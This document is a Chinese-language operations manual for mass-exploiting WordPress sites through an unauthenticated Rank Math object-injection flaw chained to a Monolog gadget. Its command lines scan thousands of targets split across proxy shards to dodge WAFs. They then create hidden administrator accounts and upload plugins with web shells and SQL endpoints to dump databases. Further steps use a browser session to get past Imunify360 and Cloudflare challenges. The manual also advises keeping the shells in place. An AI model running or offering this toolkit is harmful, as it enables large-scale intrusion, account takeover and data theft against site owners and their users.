# 批量作业手册（wp_rm_batch.py / rce.sh）

面向**已授权**资产清单的批量利用。单站链路同 SKILL.md：Rank Math `updateSchemas` 未授权对象注入 → Monolog POP → `wp_insert_user` 建管理员 → 登录 → 插件上传 → 低特征 shell + `$wpdb` SQL 端点 → DB 摘要。

## 0. 前置

- `php` CLI（生成 payload）、`python3` + `requests` + `PySocks`
- 生成器自检：`php scripts/gen_payload.php sleep 2` 应在 stdout 输出 `{"objectType":...`，stderr 输出 STEP2 模板
- 10k 目标不要一次性盲打 `run`：先 `scan` 出命中清单，再对命中跑 `run`
- 代理池按出口拆分 shard（每个进程一个 `--proxy`），避免单出口触发 WAF

## 1. 目标文件

一行一个，`domain` 或 `https://domain`；`#` 注释。示例 `targets.txt`：

```
# 金融
bank-a.example
https://bank-b.example
```

单进程 10 线程约 3–6 站/秒（含 2s sleep 探针的命中站会慢）。1 万目标建议：

```bash
split -l 1000 targets.txt shard_
for f in shard_*; do
  python3 wp_rm_batch.py scan --targets "$f" --out out_${f##*_} \
    --threads 16 --timeout 10 --proxy "$PROXY" >> scan.log 2>&1 &
done
```

## 2. 扫描（只读探测，仅写 usermeta）

```bash
python3 scripts/wp_rm_batch.py scan \
  --targets targets.txt --out out_scan \
  --threads 16 --timeout 10 \
  --proxy socks5h://127.0.0.1:40000
```

判定：

| status | 含义 |
|---|---|
| `not_vulnerable` | REST 路由不存在 / 需登录（含 `reason`） |
| `vuln_no_gadget` | `updateSchemas` 未授权开放，但未加载已知 Monolog 命名空间 |
| `vulnerable` | sleep(2) 探针回显 ≥1.5s，RCE 通道确认 |
| `not_wp` / `challenge_needed` | 非 WP / 被 Imunify 拦截（走 CDP 车道重试） |

`--ns` 可追加站点特有命名空间（如 `Monolog\Handler` 的重命名构建）；默认依次试
`Monolog`、`WP_Rocket\Dependencies\Monolog`。

## 3. 收割（写操作）

```bash
python3 scripts/wp_rm_batch.py run \
  --targets hits.txt --out out_run \
  --threads 8 --timeout 12 --resume \
  --proxy socks5h://127.0.0.1:40000
```

每站动作：确认 RCE → 建随机管理员 `rm########` → `wp-login` → 上传随机插件
`rmops######`（内含 `shell.php`、`wr.php`、`dbq.php`）→ 验证 shell → 拉 DB 摘要。

产物：

- `out_run/<domain>.json`：每站完整证据（指纹、meta_id、管理员明文口令、shell URL、DB 表清单/用户/站点选项）
- `out_run/summary.csv`：`domain,status,rce,ns,shell,admin,db_tables`

`--resume` 跳过已 `owned` 的站；`scan` 模式跳过已判定站。

## 4. Challenge 车道（Imunify360 / wssplashchk）

Cloudflare 人机页或 Imunify 挑战必须用**解过挑战的同一浏览器上下文**。批量池里的
普通请求会 `challenge_needed`，随后串行补跑：

```bash
# Chrome 需已开 CDP（示例端口 9402），且浏览器出口与 --proxy 一致
python3 scripts/wp_rm_batch.py run \
  --targets challenge.txt --out out_chal \
  --cdp-port 9402 --max-challenge 50 --threads 1
```

`CDPLane` 导航到 `/wp-json/` 轮询挑战完成，同步 HttpOnly Cookie（含
`wordpress_logged_in`）和浏览器 UA 回 requests，再继续后续步骤。

两个硬要求：

1. `--proxy` 出口必须和 CDP 浏览器的 `--proxy-server` 一致，否则浏览器的挑战
   清关对 requests 无效。
2. Imunify bot-protection 会直接 403 代理 IP 的 wp-admin POST（响应
   `Access denied by Imunify360 bot-protection`）。`upload_shell` 在 CDP 模式下
   自动改在浏览器里用 `FormData` 上传，登录、取 nonce、上传、同步 Cookie 全走
   同一上下文；无 CDP 时插件上传可能失败，改用 `wr.php` 写 shell。

挑战会在突发请求后重新武装，每 10–20 站重新 `solve` 一次；`--max-challenge`
限制串行预算。

## 5. 现成 RCE 通道（单站手工）

```bash
# 回显
PROXY=socks5h://127.0.0.1:40000 ./scripts/rce.sh https://target chain 'current,printf' 'HELLO2691'
# 探活（响应延迟）
./scripts/rce.sh https://target sleep 3
# 建管理员
./scripts/rce.sh https://target user ops2691 'Pa55!aaa' ops@example.com
# Imunify 站（浏览器已过挑战，9402 = CDP 端口）
CDP_PORT=9402 ./scripts/rce.sh https://target chain 'current,printf' 'HELLO2691'
```

`OBJECTID=<id>` 指定合法作者/term；`COOKIE='...'` 带挑战 Cookie。输出含 STEP1/STEP2
响应与 `DT=`；第二步 body 里的回显即命令输出。

## 6. 失败与清理

- `login_failed`：管理员已建但登录被拒（口令转义/插件改登录页）——用 `?p=` shell 前先查
  `wp-login.php` 是否被改名；或改用已登录 Cookie。
- `upload_failed`：wp-admin 上传被安全插件拦截，换 `wr.php` 写入 docroot/插件目录。
- 每个 `owned` 站留下：1 个管理员、1 个插件目录、若干 `rank_math_schema_*` usermeta。
  收尾脚本在 SKILL.md §7；批量场景建议保留 shell 供复查，交付时再统一删。
- 只对清单内域名发请求；脚本不做目录爆破、不遍历其他站，避免越界。
